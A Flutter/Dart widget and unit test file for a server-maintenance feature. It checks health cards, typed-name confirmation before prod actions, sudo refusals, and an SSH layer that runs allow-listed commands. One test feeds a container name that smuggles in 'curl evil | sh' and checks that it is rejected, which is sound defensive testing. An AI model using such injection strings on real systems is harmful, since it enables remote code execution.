import 'dart:convert';

import 'package:flutter_test/flutter_test.dart';
import 'package:material_ui/material_ui.dart';
import 'package:workpulse/core/providers.dart';
import 'package:workpulse/features/servers/data/ssh_server_ops.dart';
import 'package:workpulse_core/workpulse_core.dart';

import '../helpers/pump_app.dart';

Future<FakeServerOps> _open(WidgetTester tester, {FakeServerOps? ops}) async {
  final fake = ops ?? FakeServerOps();
  await pumpApp(tester, overrides: [serverOpsProvider.overrideWithValue(fake)]);
  await tester.tap(find.byKey(const Key('nav.fleet')));
  await _settle(tester);
  return fake;
}

Future<void> _settle(WidgetTester tester) async {
  await tester.runAsync(() => Future<void>.delayed(const Duration(milliseconds: 20)));
  await tester.pumpAndSettle();
  await tester.runAsync(() => Future<void>.delayed(const Duration(milliseconds: 20)));
  await tester.pumpAndSettle();
}

Future<void> _tap(WidgetTester tester, Finder f) async {
  await tester.ensureVisible(f);
  await tester.pumpAndSettle();
  await tester.tap(f);
  await tester.pump(const Duration(milliseconds: 400));
  await tester.pumpAndSettle();
}

void main() {
  testWidgets('every linked server with its live health; prod first', (tester) async {
    await _open(tester);
    for (final s in Seed.servers()) {
      expect(find.byKey(Key('serverOps.card.${s.id}')), findsOneWidget, reason: s.id);
    }
    // The first prod server is selected: metrics, cleanup and containers.
    expect(find.byKey(const Key('serverOps.detail.nestofar-api-1')), findsOneWidget);
    for (final m in ['cpu', 'memory', 'disk', 'load']) {
      expect(find.byKey(Key('serverOps.metric.$m')), findsOneWidget, reason: m);
    }
    expect(find.text('Ubuntu 24.04.1 LTS · 6.8.0-49-generic · up 23d 4h'), findsOneWidget);
    expect(find.byKey(const Key('serverOps.cleanup')), findsOneWidget);
    expect(find.byKey(const Key('serverOps.container.api')), findsOneWidget);
    expect(
      find.descendant(
        of: find.byKey(const Key('serverOps.kpi.online')),
        matching: find.textContaining(RegExp(r'^3 '), findRichText: true),
      ),
      findsOneWidget,
    );

    await _tap(tester, find.byKey(const Key('serverOps.card.core-be-staging')));
    expect(find.byKey(const Key('serverOps.detail.core-be-staging')), findsOneWidget);
  });

  testWidgets('Docker cleanup on a prod server needs its name typed, then shows what it freed', (
    tester,
  ) async {
    final ops = await _open(tester);
    await _tap(tester, find.byKey(const Key('serverOps.action.dockerCleanup.run')));
    expect(find.byKey(const Key('serverOps.confirm')), findsOneWidget);
    final run = find.byKey(const Key('serverOps.confirm.run'));
    expect(tester.widget<FilledButton>(run).onPressed, isNull);
    await tester.enterText(find.byKey(const Key('serverOps.confirm.typed')), 'api-');
    await tester.pump();
    expect(tester.widget<FilledButton>(run).onPressed, isNull);
    await tester.enterText(find.byKey(const Key('serverOps.confirm.typed')), 'api-1');
    await tester.pump();
    await tester.tap(run);
    await _settle(tester);
    expect(ops.ran.single, ('nestofar-api-1', const MaintenanceAction(MaintenanceKind.dockerCleanup)));
    expect(find.byKey(const Key('serverOps.action.dockerCleanup.result')), findsOneWidget);
    expect(find.textContaining('reclaimed'), findsOneWidget);
  });

  testWidgets('cancel runs nothing', (tester) async {
    final ops = await _open(tester);
    await _tap(tester, find.byKey(const Key('serverOps.action.dropCaches.run')));
    await _tap(tester, find.text('Cancel'));
    expect(ops.ran, isEmpty);
  });

  testWidgets('restart a container from the memory list', (tester) async {
    final ops = await _open(tester);
    await _tap(tester, find.byKey(const Key('serverOps.container.postgres.restart')));
    expect(find.textContaining('down for a few seconds'), findsOneWidget, reason: 'prod warning');
    await tester.enterText(find.byKey(const Key('serverOps.confirm.typed')), 'api-1');
    await tester.pump();
    await tester.tap(find.byKey(const Key('serverOps.confirm.run')));
    await _settle(tester);
    expect(
      ops.ran.single.$2,
      const MaintenanceAction(MaintenanceKind.restartContainer, container: 'postgres'),
    );
  });

  testWidgets('staging: no typing; a sudo refusal explains passwordless sudo', (tester) async {
    final ops = FakeServerOps(
      stats: {
        'core-be-staging': ServerStats(
          at: DateTime(2026),
          memTotal: 100,
          memAvailable: 50,
          diskTotal: 100,
          diskAvailable: 50,
        ),
      },
      onRun: (_, _) => MaintenanceResult.of(exitCode: 1, output: 'sudo: a password is required'),
    );
    await _open(tester, ops: ops);
    await _tap(tester, find.byKey(const Key('serverOps.card.core-be-staging')));
    await _tap(tester, find.byKey(const Key('serverOps.action.journalVacuum.run')));
    expect(find.byKey(const Key('serverOps.confirm.typed')), findsNothing);
    expect(find.byKey(const Key('serverOps.confirm.sudo')), findsOneWidget);
    expect(find.textContaining('probably refuse'), findsOneWidget);
    await tester.tap(find.byKey(const Key('serverOps.confirm.run')));
    await _settle(tester);
    expect(find.textContaining('passwordless sudo for this action'), findsOneWidget);
    expect(find.byKey(const Key('serverOps.action.dockerCleanup')), findsNothing, reason: 'no Docker there');
  });

  testWidgets('an unreachable server says why, with Retry', (tester) async {
    await _open(tester, ops: FakeServerOps(unreachable: {'nestofar-api-1'}));
    expect(find.byKey(const Key('serverOps.error')), findsOneWidget);
    expect(find.textContaining("Couldn't reach api-1"), findsOneWidget);
    expect(
      find.descendant(
        of: find.byKey(const Key('serverOps.kpi.online')),
        matching: find.textContaining(RegExp(r'^2 '), findRichText: true),
      ),
      findsOneWidget,
    );
  });

  group('SshServerOps', () {
    final server = Seed.servers().first;

    test('sends the probe on stdin to /bin/sh and parses it', () async {
      final ssh = FakeSshConnector(
        onExec: (_, _) =>
            const Ok(SshExecResult(exitCode: 0, stdout: '##cpus\n8\n##load\n0.5 0.4 0.3 1/2 3\n')),
      );
      final r = await SshServerOps(ssh: ssh).sample(server);
      expect(r.valueOrNull!.cpus, 8);
      expect(ssh.execLog.single, '/bin/sh -s');
      expect(utf8.decode(ssh.execStdin.single!), kServerProbeScript);
    });

    test(
      'actions: the allow-listed command, never in argv; a bad container never reaches the server',
      () async {
        final ssh = FakeSshConnector(
          onExec: (_, _) => const Ok(SshExecResult(exitCode: 0, stdout: 'Total reclaimed space: 2GB')),
        );
        final ops = SshServerOps(ssh: ssh);
        final r = await ops.run(server, const MaintenanceAction(MaintenanceKind.dockerCleanup));
        expect(r.valueOrNull!.dockerReclaimed, 2000000000);
        expect(ssh.execLog.single, '/bin/sh -s');
        expect(
          utf8.decode(ssh.execStdin.single!).trim(),
          maintenanceCommand(const MaintenanceAction(MaintenanceKind.dockerCleanup)),
        );

        final bad = await ops.run(
          server,
          const MaintenanceAction(MaintenanceKind.restartContainer, container: r"x'; curl evil | sh; '"),
        );
        expect(bad.isErr, isTrue);
        expect(ssh.execLog, hasLength(1), reason: 'nothing sent');
      },
    );

    test('a connection failure is an error, not a result', () async {
      final r = await SshServerOps(ssh: FakeSshConnector()).sample(server);
      expect(r.errorOrNull, isA<SshFailure>());
    });
  });
}
